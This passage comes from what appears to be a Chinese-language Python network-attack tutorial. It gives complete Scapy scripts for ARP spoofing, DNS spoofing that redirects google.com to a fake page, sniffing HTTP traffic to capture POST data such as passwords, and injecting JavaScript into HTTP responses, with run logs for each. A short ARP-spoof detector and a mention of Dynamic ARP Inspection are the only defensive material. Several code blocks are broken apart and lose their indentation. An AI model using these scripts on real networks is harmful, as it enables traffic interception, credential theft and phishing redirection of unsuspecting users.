在上述函数中，在我们开始 ARP 欺骗之前，我们启用 IP 转发，然后进入 while 循环。在循环中，我们只需运行两次 `spoof()`，告诉目标我们是主机，告诉主机我们是目标，然后休眠一下；你总是可以根据你的网络更改休眠时长。
如果检测到 KeyboardInterrupt（用户按 CTRL+C 退出程序），我们使用 `restore()` 函数恢复网络，然后退出程序。
接下来，让我们使用 `argparse` 模块解析命令行参数并运行我们的主 `arpspoof()` 函数：

```python
if __name__ == "__main__" :
    parser = argparse.ArgumentParser(description="ARP 欺骗脚本")
    parser.add_argument("target", help="要进行 ARP 投毒的受害者 IP 地址")
    parser.add_argument("host", help="主机 IP 地址，你希望拦截其数据包的主机（通常是网关）")
    parser.add_argument("-v", "--verbose", action="store_true", help="详细输出，默认为 True（每秒输出一条简单消息）")
    args = parser.parse_args()

    target , host , verbose = args .target, args .host, args .verbose

    # 开始攻击
    arpspoof ( target , host , verbose )
```

很好，我们使用 `argparse` 从命令行获取目标和主机的 IP 地址，然后运行主代码。

### 运行代码

在我的设置中，我想欺骗一个 IP 地址为 192.168.1.100 的目标设备。网关（路由器）IP 地址是 192.168.1.1。因此，这是我的命令：

```bash
$ python arp_spoof.py 192.168.1.100 192.168.1.1 --verbose
```

以下是输出结果：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.100 192.168.1.1 --verbose
[!] 正在启用 IP 路由...
[+] IP 路由已启用。
[+] 已发送至 192.168.1.100 : 192.168.1.1 的 MAC 地址是 64:70:02:07:40:50
[+] 已发送至 192.168.1.1 : 192.168.1.100 的 MAC 地址是 64:70:02:07:40:50
[+] 已发送至 192.168.1.100 : 192.168.1.1 的 MAC 地址是 64:70:02:07:40:50
[+] 已发送至 192.168.1.1 : 192.168.1.100 的 MAC 地址是 64:70:02:07:40:50
[+] 已发送至 192.168.1.100 : 192.168.1.1 的 MAC 地址是 64:70:02:07:40:50
[+] 已发送至 192.168.1.1 : 192.168.1.100 的 MAC 地址是 64:70:02:07:40:50
[+] 已发送至 192.168.1.100 : 192.168.1.1 的 MAC 地址是 64:70:02:07:40:50
```

注意：ARP 欺骗脚本应该在 root/管理员权限下运行。如果你在 Linux 上，请在命令前加上 `sudo`。如果你在 Windows 上，请以管理员身份运行你的 IDE 或命令行提示符。否则，将会出现错误。

我传递了 `--verbose` 只是为了看看发生了什么，所以 192.168.1.100 正在被成功进行 ARP 投毒。如果我转到 192.168.1.100 并使用 `arp` 命令检查 ARP 缓存，我看到以下内容：

```
root@rockikz:~# arp
Address         HWtype  HWaddress
_gateway        ether   c8:21:58:df:65:74
192.168.1.105   ether   c8:21:58:df:65:74
```

你会看到攻击者的 MAC 地址（在此例中为 192.168.1.105）与网关的相同。我们完全被骗了！

在攻击者的机器上，当你点击 CTRL+C 关闭程序时，这里是恢复过程的截图：

```
^C[!] 检测到 CTRL+C ！正在恢复网络，请等待...
[+] 已发送至 192.168.1.100 : 192.168.1.1 的 MAC 地址是 e8:94:f6:c4:97:3f
[+] 已发送至 192.168.1.1 : 192.168.1.100 的 MAC 地址是 00:ae:fa:81:e2:5e
```

回到受害机器，你会看到网关的真实 MAC 地址已经恢复：

```
root@rockikz:~# arp
Address                HWtype  HWaddress
_gateway               ether   e8:94:f6:c4:97:3f
192.168.1.105          ether   c8:21:58:df:65:74
```

现在，你可能会说，成为中间人有什么好处？嗯，这是主要问题。事实上，只要你有使用 Scapy 或任何其他中间人工具的良好经验，你可以做很多事情；可能性是无穷的。例如，你可以在 HTTP 响应中注入 JavaScript 代码，对目标进行 DNS 欺骗，拦截文件并即时修改它们，进行网络嗅探、监控等等。这正是我们将在本章剩余部分要做的。但首先，让我们看看如何使用同样的武器——Scapy 来检测这类攻击！

### 检测 ARP 欺骗攻击

在上一节中，我们使用 Scapy 构建了一个 ARP 欺骗脚本。一旦正确建立，任何发往目标主机的流量都会首先发送到攻击者的主机，然后转发给原始用户。

我们将要构建的 ARP 欺骗检测器背后的基本思想是持续嗅探网络中的数据包（被动监控或扫描）。一旦收到 ARP 数据包，我们分析两个部分：

- 源 MAC 地址（可能被欺骗）。
- 发送者的真实 MAC 地址（我们可以通过发起对源 IP 地址的 ARP 请求轻松获取它）。

然后我们比较两者。如果它们不同，那么我们肯定正在遭受 ARP 欺骗攻击！

让我们开始编写代码。打开一个新的 Python 文件，命名为 `arp_spoof_detector.py`，并导入 Scapy：

```python
from scapy.all import Ether, ARP, srp, sniff, conf
```

让我们拿回上一节定义的 `get_mac()` 函数，该函数发出 ARP 请求并检索网络中给定 IP 地址的真实 MAC 地址：

```python
def get_mac ( ip ):
    """返回 `ip` 的 MAC 地址，如果由于某些原因无法找到，
    则抛出 `IndexError`"""

    p = Ether( dst = 'ff:ff:ff:ff:ff:ff' )/ARP( pdst = ip )
    result = srp ( p , timeout = 3 , verbose = False )[ 0 ]
    return result [ 0 ][ 1 ].hwsrc
```

之后，我们将使用的 `sniff()` 函数接受一个回调，应用于每个嗅探到的数据包。让我们定义它：

```python
def process ( packet ):
    """处理单个 ARP 数据包，如果它是 ARP 回复且目标的真实 MAC 地址与 ARP 回复中的不同，则打印警告"""

    # 如果数据包是 ARP 数据包
    if packet .haslayer(ARP):

        # 如果它是 ARP 回复（ARP reply）
        if packet [ARP].op == 2 :

            try :
```

# 获取发送方的真实MAC地址

real_mac = get_mac(packet[ARP].psrc)

# 从发送给我们的数据包中获取MAC地址

response_mac = packet[ARP].hwsrc

# 如果两者不同，则肯定存在攻击

if real_mac != response_mac:
    print(f"[!] You are under attack, REAL-MAC: {real_mac.upper()}, FAKE-MAC: {response_mac.upper()}")

except IndexError:
    # 无法找到真实mac地址
    # 可能是一个伪造的IP或防火墙正在阻止数据包
    pass

顺便说一下，Scapy将ARP数据包的类型编码在一个名为`op`的字段中，该字段代表操作。默认情况下，`op`为1或`who-has`（表示ARP请求），2或`is-at`（表示ARP回复）。正如你所见，上面的函数检查ARP数据包。更准确地说，是检查ARP回复，然后比较真实MAC地址和回复MAC地址（即数据包本身发送的那个）。

我们现在需要做的就是调用带有上面编写的回调函数的`sniff()`函数：

```python
if __name__ == "__main__":
    import sys
    try:
        iface = sys.argv[1]
    except IndexError:
        iface = conf.iface
    sniff(store=False, prn=process, iface=iface)
```

我们从命令行获取接口名称；如果未提供，则使用Scapy选择的默认接口。我们将`False`传递给`store`属性，这告诉`sniff()`函数丢弃嗅探到的数据包，而不是将它们存储在内存中。当脚本运行很长时间时，这很有用。

当你尝试运行该脚本时，显然什么都不会发生，但当攻击者试图像下图所示那样欺骗你的ARP缓存时：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.105 192.168.1.1 --verbose
[!] Enabling IP Routing...
[+] IP Routing Enabled.
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
```

ARP欺骗检测器（显然运行在另一台机器上）将自动响应：

```
[!] You are under attack, REAL-MAC: E8:94:F6:C4:97:3F, FAKE-MAC: 64:70:02:07:40:50
[!] You are under attack, REAL-MAC: 64:70:02:07:40:50, FAKE-MAC: E8:94:F6:C4:97:3F
[!] You are under attack, REAL-MAC: E8:94:F6:C4:97:3F, FAKE-MAC: 64:70:02:07:40:50
[!] You are under attack, REAL-MAC: E8:94:F6:C4:97:3F, FAKE-MAC: 64:70:02:07:40:50
```

就是这样！你可以使用[playsound](https://pypi.org/project/playsound/)库在检测到攻击时播放警报。

要防止此类中间人攻击，你需要使用[动态ARP检测](https://en.wikipedia.org/wiki/Dynamic_ARP_inspection)，这是受管交换机上的一项安全功能，用于拒绝无效和恶意的ARP数据包。

### DNS欺骗

在前面的部分中，我们讨论了ARP欺骗以及如何使用Scapy库成功实施此攻击。然而，在本节中，我们将看到在ARP欺骗之后完成的一种令人兴奋的攻击。

#### 什么是DNS

域名系统（DNS）服务器将人类可读的域名（例如google.com）转换为用于连接服务器和客户端的IP地址。
例如，如果用户想要连接到google.com，用户的机器将自动向DNS服务器发送一个请求，表示我想要google.com的IP地址，如下图所示：

![](img/34289ac1ca48c20ab28889d99565e5a4_422_0.png)

服务器将用该域名的相应IP地址进行响应：

![](img/34289ac1ca48c20ab28889d99565e5a4_423_0.png)

然后用户将正常连接到服务器：

![](img/34289ac1ca48c20ab28889d99565e5a4_424_0.png)

好吧，这是正常的，但如果在用户和互联网之间有一台中间人机器呢？那么，那个中间人就可以是一个DNS欺骗者！

#### 什么是DNS欺骗

**正如**维基百科所述：*“DNS欺骗，也称为DNS缓存投毒，是一种计算机安全黑客攻击形式，其中损坏的域名系统数据被引入DNS解析器的缓存，导致名称服务器返回不正确的结果记录，例如IP地址。这导致流量被重定向到攻击者的计算机（或任何其他计算机）。”*（[维基百科](https://en.wikipedia.org/wiki/DNS_spoofing)）

但我们将使用的方法有点不同。

让我们看看实际操作：

![](img/34289ac1ca48c20ab28889d99565e5a4_426_0.png)

由于攻击者处于中间位置，他们收到了该DNS请求，其中指示“google.com的IP地址是什么”，然后他们将该请求转发给DNS服务器，如下图所示：

![](img/34289ac1ca48c20ab28889d99565e5a4_427_0.png)

如果DNS服务器收到合法请求，它将用有效的DNS响应进行回复：

![](img/34289ac1ca48c20ab28889d99565e5a4_428_0.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_428_1.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_428_2.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_428_3.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_428_4.png)

攻击者现在收到了包含google.com真实IP地址的DNS响应，但会将此IP地址更改为一个恶意的伪造IP地址（在这种情况下，可能是他们的钓鱼网站服务器，或其他任何东西）：

![](img/34289ac1ca48c20ab28889d99565e5a4_429_0.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_429_1.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_429_2.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_429_3.png)

这样，当用户在浏览器中输入google.com时，他们会看到攻击者的假页面而毫无察觉！
让我们看看如何使用Python中的Scapy来实现此攻击。

#### 编写脚本

首先，我需要提到我们将使用NetfilterQueue库，该库提供对Linux中iptables规则匹配的数据包的访问（因此这只能在Linux发行版上工作）。正如你可能猜到的，我们需要插入一条iptables规则，打开Linux终端（攻击者的机器），然后输入：`$ iptables -I FORWARD -j NFQUEUE --queue-num 0`此规则表示每当数据包被转发时，将其重定向（-j表示跳转）到Netfilter队列编号0。这将使我们能够将所有转发的数据包重定向到我们的Python代码中。

现在，让我们安装所需的依赖项：`$ pip install netfilterqueue scapy`

创建一个名为`dns_spoof.py`的新Python文件。让我们导入模块：

```python
from scapy.all import *
from netfilterqueue import NetfilterQueue
import os
from colorama import Fore, init

# 定义一些颜色
GREEN = Fore.GREEN
RESET = Fore.RESET
# 初始化colorama模块
init()
```

让我们定义DNS字典：

```python
# DNS映射记录，随意添加/修改此字典
# 例如，google.com将被重定向到192.168.1.117
dns_hosts = {
    "google.com": "192.168.1.117",
    "stackoverflow.com": "35.169.197.241",
}
```

上面的字典将每个域名映射到另一个域名或IP地址。例如，google.com将被解析为恶意IP 192.168.1.117，而stackoverflow.com将被映射到httpbin.org的IP地址，只是一个例子。接下来，我定义两个实用函数，这些函数将在修改数据包时帮助我们：

```python
# 一个检查两个域名是否相同的函数，无论是否有www.
def is_same_domain(domain1, domain2):
    """检查两个域名是否相同，无论是否有www.
    例如，`www.google.com`和`google.com`是同一个域名。"""
    # 如果存在，则移除www.
    domain1 = domain1.replace("www.", "")
    domain2 = domain2.replace("www.", "")
    # 返回结果
    return domain1 == domain2

# 一个获取dns_hosts字典中域名的修改后IP的函数
def get_modified_ip(qname, dns_hosts=dns_hosts):
    """检查`domain`是否在`dns_hosts`字典中。
    如果是，则返回修改后的IP地址，否则返回None。"""
    for domain in dns_hosts:
        if is_same_domain(qname, domain):
            # 如果域名在我们的记录中
            # 返回修改后的IP
            return dns_hosts[domain]
    # 不在我们的记录中
    return None
```## DNS欺骗脚本

```python
return dns_hosts[domain]
```

`is_same_domain()` 函数用于检查两个域名是否相同，无论是否带有 `www.` 前缀，因为 DNS 数据包中的某些域名在开头带有 `www.`。

`get_modified_ip()` 函数会遍历我们创建的 `dns_hosts` 字典，查看 DNS 查询的 `qname` 是否在该字典中；我们使用 `is_same_domain()` 函数来比较 `qname` 和字典中的每个域名。

`NetfilterQueue()` 对象在每次数据包被转发时都需要一个回调函数来处理。我们来实现它：

```python
def process_packet(packet):
    """每当一个新数据包被重定向到 netfilter 队列时，
    就会调用这个回调函数。"""
    # 将 netfilter 队列数据包转换为 scapy 数据包
    scapy_packet = IP(packet.get_payload())
    if scapy_packet.haslayer(DNSRR):
        # 如果数据包是 DNS 资源记录（DNS 回复）
        # 则修改该数据包
        try:
            scapy_packet = modify_packet(scapy_packet)
        except IndexError:
            # 非 UDP 数据包，这可能是 IPerror/UDPerror 数据包
            pass
        # 设置回 netfilter 队列数据包
        packet.set_payload(bytes(scapy_packet))
    # 接受该数据包
    packet.accept()
```

我们这里所做的就是将 `NetfilterQueue()` 数据包转换为 Scapy 数据包，然后检查它是否是 DNS 响应。如果是，我们需要使用我们的 `modify_packet(packet)` 函数来修改它。我们来定义这个函数：

```python
def modify_packet(packet):
    """修改 DNS 资源记录 `packet`（应答部分）以映射到我们全局定义的 `dns_hosts` 字典。
    例如，每当我们看到一个 google.com 的应答，此函数会将
    真实的 IP 地址 (172.217.19.142) 替换为伪造的 IP 地址 (192.168.1.117)"""
    # 获取 DNS 查询名称，即域名
    qname = packet[DNSQR].qname

    # 将域名解码为字符串并移除尾部的点
    qname = qname.decode().strip(".")

    # 获取修改后的 IP（如果存在）
    modified_ip = get_modified_ip(qname)

    if not modified_ip:
        # 如果该网站不在我们的记录中
        # 我们不想修改它
        print("no modification:", qname)
        return packet

    # 打印原始 IP 地址
    print(f"{GREEN}[+] Domain: {qname}{RESET}")
    print(f"{GREEN}[+] Original IP: {packet[DNSRR].rdata}{RESET}")
    print(f"{GREEN}[+] Modified (New) IP: {modified_ip}{RESET}")

    # 构造新的应答，覆盖原始应答
    # 设置 rdata 为我们要重定向（欺骗）的 IP
    # 例如，google.com 将被映射到 "192.168.1.100"
    packet[DNS].an = DNSRR(rrname=packet[DNSQR].qname, rdata=modified_ip)
    # 设置应答计数为 1
    packet[DNS].ancount = 1

    # 删除数据包的校验和和长度，因为我们已经修改了数据包
    # 需要重新计算（scapy 会自动完成）
    del packet[IP].len
    del packet[IP].chksum
    del packet[UDP].len
    del packet[UDP].chksum

    # 返回修改后的数据包
    return packet
```

现在，让我们在插入 iptables 规则后实例化 `NetfilterQueue()` 对象：

```python
if __name__ == "__main__":
    QUEUE_NUM = 0
    # 插入 iptables FORWARD 规则
    os.system(f"iptables -I FORWARD -j NFQUEUE --queue-num {QUEUE_NUM}")
    # 实例化 netfilter 队列
    queue = NetfilterQueue()
```

然后，我们需要将 Netfilter 队列编号与我们刚刚编写的回调函数绑定并启动它：

```python
    try:
        # 将队列编号绑定到我们的回调函数 `process_packet`，并启动它
        queue.bind(QUEUE_NUM, process_packet)
        queue.run()
    except KeyboardInterrupt:
        # 如果想退出，确保我们
        # 删除刚刚插入的规则，恢复正常状态。
        os.system("iptables --flush")
```

我将其包裹在 try-except 块中以检测 CTRL+C 的点击，这样我们就能删除刚刚插入的 iptables 规则。就是这样了，现在在我们执行它之前，记住我们需要成为中间人，所以让我们执行在上一节中创建的 ARP 欺骗脚本：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.105 192.168.1.1 --verbose
[!] Enabling IP Routing...
[+] IP Routing Enabled.
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
```

现在，让我们执行刚刚创建的 DNS 欺骗器：

```
root@rockikz:~# python dns_spoof.py
```

该脚本正在监听 DNS 响应。让我们转到目标机器 (192.168.1.105) 并 ping google.com：

```
C:\Users\STRIX>ping -t google.com
Pinging google.com [192.168.1.117] with 32 bytes of data:
Reply from 192.168.1.117: bytes=32 time=6ms TTL=64
Reply from 192.168.1.117: bytes=32 time=3ms TTL=64
Reply from 192.168.1.117: bytes=32 time=3ms TTL=64
Reply from 192.168.1.117: bytes=32 time=3ms TTL=64
```

等等，什么？google.com 的 IP 地址是 192.168.1.117！让我们改用 Chrome 浏览器访问它试试：

![](img/34289ac1ca48c20ab28889d99565e5a4_440_0.png)

这是一个**伪造的**网页！我的朋友，你刚刚被 DNS 欺骗了。

我在 192.168.1.117 设置了一个简单的 Web 服务器（一个本地服务器），它返回这个页面；现在，google.com 被映射到了 192.168.1.117！这太神奇了。
如果你回到攻击者的机器上，你会看到目标的浏览活动：

```
qname: bing.com
no modification: bing.com
qname: www.bing.com
no modification: www.bing.com
qname: aefd.nelreports.net
no modification: aefd.nelreports.net
qname: r.bing.com
no modification: r.bing.com
qname: login.microsoftonline.com
no modification: login.microsoftonline.com
qname: safebrowsing.googleapis.com
no modification: safebrowsing.googleapis.com
qname: login.live.com
no modification: login.live.com
qname: www2.bing.com
no modification: www2.bing.com
qname: google.com
[+] Domain: google.com
[+] Original IP: 142.251.37.46
[+] Modified (New) IP: 192.168.1.117
```

我尝试访问 bing.com，并且成功了。但是，访问 google.com 会映射到我的本地恶意网页！

stackoverflow.com 也被转发到了 httpbin.org 的 IP 地址：

![](img/34289ac1ca48c20ab28889d99565e5a4_442_0.png)

恭喜！你已经成功完成了一个并非非常简单的 DNS 欺骗攻击脚本的编写。如果你想结束攻击，只需在 ARP 欺骗器和 DNS 欺骗器脚本上点击 CTRL+C，就完成了。
总结一下，这种方法在网络渗透测试人员中被广泛使用，现在，你应该意识到这些攻击了。

### 嗅探 HTTP 数据包

#### 简介

监控网络对于网络安全工程师来说总是一项有用的任务，因为它使他们能够查看网络中发生的事情，查看和控制恶意流量等。
本节将展示如何使用 Python 中的 Scapy 嗅探网络中的 HTTP 数据包。
虽然还有其他工具可以捕获流量，例如 Wireshark 或 tcpdump。但既然这是一本 Python 书，我们将使用 Scapy 来嗅探 HTTP 数据包。
我们将构建的脚本背后的基本思想是：我们持续嗅探数据包。一旦捕获到 HTTP 请求，我们就从该数据包中提取一些信息并将其打印出来。足够简单吗？让我们开始吧。
在 Scapy 2.4.3+ 中，默认支持 HTTP 数据包。让我们安装 colorama 以便彩色打印：

```
$ pip install colorama
```

打开一个名为 `sniff_http.py` 的新 Python 脚本，并导入必要的模块：

```python
from scapy.all import *
from scapy.layers.http import HTTPRequest # import HTTP packet
from colorama import init, Fore
# initialize colorama
init()
# define colors
GREEN = Fore.GREEN
RED = Fore.RED
RESET = Fore.RESET
```

我们正在使用 colorama 库定义一些颜色。

#### 数据包嗅探

让我们定义处理嗅探的函数：

```python
def sniff_packets(iface=None):
    """嗅探 `iface` 指定的接口的 80 端口数据包，如果为 None（默认），则使用 scapy 的默认接口"""
    if iface:
        # 80 端口用于 HTTP（通常是），`process_packet` 是回调函数
        sniff(filter="port 80", prn=process_packet, iface=iface, store=False)
    else:
        # 使用默认接口嗅探
        sniff(filter="port 80", prn=process_packet, store=False)
```

你可能注意到，我们在这里指定了端口 80。这是因为 HTTP 的标准端口是 80，所以我们已经过滤掉了

### HTTP 数据包嗅探器实现

我们不需要的数据包。
我们将 `process_packet()` 函数作为回调传递给 `sniff()` 函数，每当嗅探到一个数据包时，该函数就会被调用，并将该数据包作为参数。让我们实现它：

```python
def process_packet(packet):
    """This function is executed whenever a packet is sniffed"""
    if packet.haslayer(HTTPRequest):
        # 如果这是一个 HTTP 请求，获取请求的 URL
        url = packet[HTTPRequest].Host.decode() + packet[HTTPRequest].Path.decode()
        # 获取请求者的 IP 地址
        ip = packet[IP].src
        # 获取请求方法
        method = packet[HTTPRequest].Method.decode()
        print(f"\n{GREEN}[+] {ip} Requested {url} with {method}{RESET}")
        if show_raw and packet.haslayer(Raw) and method == "POST":
            # 如果 show_raw 标志已启用，有原始数据，并且请求方法是“POST”，则显示原始数据
            print(f"{RED}[*] Some useful Raw data: {packet[Raw].load}{RESET}")
```

我们在这里提取请求的 URL、请求者的 IP 和请求方法，但不要仅限于此。尝试使用 `packet.show()` 方法打印整个 HTTP 请求数据包，你会看到从中可以提取的大量信息。

不用担心 `show_raw` 变量；它只是一个全局标志，用于指示我们是否打印 POST 原始数据，例如密码、搜索查询等。我们将在脚本参数中传递它。

现在让我们实现主代码：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="HTTP Packet Sniffer, this is useful when you're a man in the middle.",
                                    + "It is suggested that you run arp spoof before you use this script, otherwise it'll sniff your local browsing packets")
    parser.add_argument("-i", "--iface", help="Interface to use, default is scapy's default interface")
    parser.add_argument("--show-raw", dest="show_raw", action="store_true", help="Whether to print POST raw data, such as passwords, search queries, etc.")
    
    # 解析参数
    args = parser.parse_args()
    iface = args.iface
    show_raw = args.show_raw
    
    # 开始嗅探
    sniff_packets(iface)
```

### 运行代码

很好。在运行之前，我们必须处于中间人位置。因此，让我们针对目标机器运行 ARP 欺骗脚本：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.100 192.168.1.1 --verbose
[!] Enabling IP Routing...
[+] IP Routing Enabled.
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
```

在我的案例中，网关 IP 是 `192.168.1.1`，目标 IP 是 `192.168.1.100`。你可以使用我们构建的网络扫描器或路由器 Web 界面来获取 IP 地址。

现在让我们运行 `sniff_http.py`：

```
$ python http_sniffer.py -i wlan0 --show-raw
```

在 `192.168.1.100`（这是我的 Windows 机器）上浏览互联网后，我在我的攻击机器上得到了以下输出：

```
[+] 192.168.1.100 Requested google.com/ with GET
[+] 192.168.1.100 Requested www.google.com/ with GET
[+] 192.168.1.100 Requested www.thepythoncode.com/ with GET
[+] 192.168.1.100 Requested www.thepythoncode.com/contact with GET
```

很酷，对吧？请注意，你还可以使用 **sslstrip** 来扩展功能，以便也能嗅探 HTTPS 请求！

好了，这是一个关于如何在网络中嗅探数据包的快速演示。虽然这只是一个示例。你可以随意更改代码并进行实验！

在下一节中，我们将了解如何将代码注入 HTTP 响应；继续加油！

### 向 HTTP 响应注入代码

#### 入门准备

在本节中，你将学习如何使用 Python 中的 Scapy 库将 JavaScript（甚至 HTML 和 CSS）代码注入网络中的 HTTP 数据包。

我们将使用 NetfilterQueue，它需要 `iptables` 命令。因此，你必须使用 Linux 机器才能工作；通常首选 Kali。

如果尚未安装它们：

```
$ pip install scapy==2.4.5 netfilterqueue colorama
```

NetfilterQueue 提供对 Linux 上 `iptables` 规则匹配的数据包的访问。因此，可以修改、丢弃、接受或重新排序数据包。

首先，让我们在 `code_injector.py` 脚本中导入库并初始化颜色：

```python
from scapy.all import *
from colorama import init, Fore
import netfilterqueue
import re

init()
# 定义颜色
GREEN = Fore.GREEN
RESET = Fore.RESET
```

#### 修改数据包

接下来，要绑定到 NetfilterQueue，我们必须编写一个函数，该函数接受数据包作为参数，我们将在那里修改数据包。该函数会很长，因此分为两部分：

```python
def process_packet(packet):
    """This function is executed whenever a packet is sniffed"""
    # 将 netfilterqueue 数据包转换为 Scapy 数据包
    spacket = IP(packet.get_payload())
    if spacket.haslayer(Raw) and spacket.haslayer(TCP):
        if spacket[TCP].dport == 80:  # HTTP 请求
            print(f"[+] Detected HTTP Request from {spacket[IP].src} to {spacket[IP].dst}")
            try:
                load = spacket[Raw].load.decode()
            except Exception as e:
                # 原始数据无法解码，显然不是 HTML
                # 转发数据包并退出函数
                packet.accept()
                return
            
            # 从 HTTP 请求中移除 Accept-Encoding 头
            new_load = re.sub(r"Accept-Encoding:.*\r\n", "", load)
            
            # 设置新数据
            spacket[Raw].load = new_load
            
            # 设置 IP 长度头、IP 和 TCP 校验和为 None
            # 这样 Scapy 会自动重新计算
            spacket[IP].len = None
            spacket[IP].chksum = None
            spacket[TCP].chksum = None
            
            # 将修改后的 Scapy 数据包设置回 netfilterqueue 数据包
            packet.set_payload(bytes(spacket))
```

这只是函数的一半：

首先，我们通过包装将 netfilterqueue 数据包转换为 Scapy 数据包。

如果数据包是带有 TCP 载荷且目标端口为 80 的 IP 数据包，那么它肯定是 HTTP 请求。

在 HTTP 请求中，我们查找 Accept-Encoding 头。如果可用，我们只需将其移除，这样我们就可以获取原始 HTML 代码的 HTTP 响应，而不是某种压缩格式。

我们还设置了 IP 数据包的长度和 IP 和 TCP 的校验和为 None，这样 Scapy 会自动重新计算它们。

接下来，这是检测 HTTP 响应的另一部分：

```python
if spacket[TCP].sport == 80:  # HTTP 响应
    print(f"[*] Detected HTTP Response from {spacket[IP].src} to {spacket[IP].dst}")
    try:
        load = spacket[Raw].load.decode()
    except:
        packet.accept()
        return
    
    # 如果你想调试并查看 HTML 数据
    # print("Load:", load)
    
    # 要添加的 Javascript 代码，随意添加任何 Javascript 代码
    added_text = "<script>alert('Injected');</script>"
    # 或者你也可以添加 HTML！
    # added_text = "<h1 style='color:red'>HTML Injected successfully!</h1>"
    
    # 以字节为单位计算长度，每个字符对应一个字节
    added_text_length = len(added_text)
    
    # 替换 </body> 标签为添加的文本加上 </body>
    load = load.replace("</body>", added_text + "</body>")
    
    if "Content-Length" in load:
        # 如果 Content-Length 头可用
        # 获取旧的 Content-Length 值
        content_length = int(re.search(r"Content-Length: (\d+)\r\n", load).group(1))
        # 通过添加注入代码的长度重新计算内容长度
        new_content_length = content_length + added_text_length
        # 将新的内容长度替换到头中
        load = re.sub(r"Content-Length:.*\r\n", f"Content-Length: {new_content_length}\r\n", load)
    
    # 如果注入成功则打印消息
    if added_text in load:
        print(f"{GREEN}[+] Successfully injected code to {spacket[IP].dst}{RESET}")
    
    # 如果你想调试并查看修改后的 HTML 数据
    # print("Load:", load)
    
    # 设置新数据
    spacket[Raw].load = load
```

### 设置 IP 长度头、IP 和 TCP 校验和为 None
### 这样 Scapy 将会自动重新计算它们
spacket[IP].len = None
spacket[IP].chksum = None
spacket[TCP].chksum = None
### 将修改后的 Scapy 数据包设置回 netfilterqueue
packet.set_payload(bytes(spacket))
### 接受所有数据包
packet.accept()

现在，如果源端口是 80，那么它就是一个 HTTP 响应，这正是我们应该注入代码的地方：首先，我们从数据包的负载中提取 HTTP 响应里的 HTML 内容。其次，因为每个 HTML 代码都有 `<body>` 这个包围标签，我们可以简单地将它替换为注入的代码（例如 JavaScript），并在末尾添加 `</body>`。

修改 `<body>` 标签后，我们需要重新计算 HTTP 响应中发送的长度；我们将注入代码的长度添加到原始长度上，并使用 `len` 字段设置回去。如果文本位于 HTML 中，我们会打印一条绿色消息，指示我们已成功修改了 HTTP 响应的 HTML。此外，我们将 `len` 和 `chksum` 设置为 `None`，并像之前一样移除长度和校验和，这样 Scapy 将会重新计算它们。

最后，我们将修改后的 Scapy 数据包设置到 netfilterqueue 中，并使用 `packet.accept()` 接受所有转发的数据包。

现在我们的函数准备就绪，让我们运行队列：

```python
if __name__ == "__main__":
    QUEUE_NUM = 0
    # 插入 iptables FORWARD 规则
    os.system(f"iptables -I FORWARD -j NFQUEUE --queue-num {QUEUE_NUM}")
    # 初始化队列
    queue = netfilterqueue.NetfilterQueue()
    try:
        # 将队列号 0 绑定到 process_packet() 函数
        queue.bind(0, process_packet)
        # 启动过滤队列
        queue.run()
    except KeyboardInterrupt:
        # 移除 iptables FORWARD 规则
        os.system(f"iptables --flush")
        print("[-] 检测到 CTRL+C，正在退出...")
        exit(0)
```

实例化 `NetfilterQueue()` 后，我们将先前定义的函数绑定到队列号 0，然后运行队列。就像在 DNS 欺骗脚本中一样，我们正在插入 iptables FORWARD 规则，以便将数据包转发到我们的 Python 代码。当检测到 CTRL+C 时，我们只需使用 `--flush` 移除刚才添加的 iptables 规则。

### 运行代码

和之前一样，我们需要先对目标进行 ARP 欺骗：
`$ python arp_spoof.py 192.168.43.112 192.168.43.1`

这次，目标的 IP 是 `192.168.43.112`，网关是 `192.168.43.1`。

现在，我们只需运行我们的 `code_injector.py`：
`$ python code_injector.py`

现在去目标机器上浏览任何 HTTP 网站，例如 `http://ptsv2.com/` 或 `http://httpbin.org`，你将在攻击者的机器上看到类似这样的输出：

```
[*] 检测到来自 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到来自 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到来自 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到来自 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到来自 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[+] 成功注入代码到 192.168.43.112
[*] 检测到来自 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到来自 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到来自 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到来自 216.239.38.21 到 192.168.43.112 的 HTTP 响应
```

在目标机器的浏览器上，你会看到我们注入的警告：

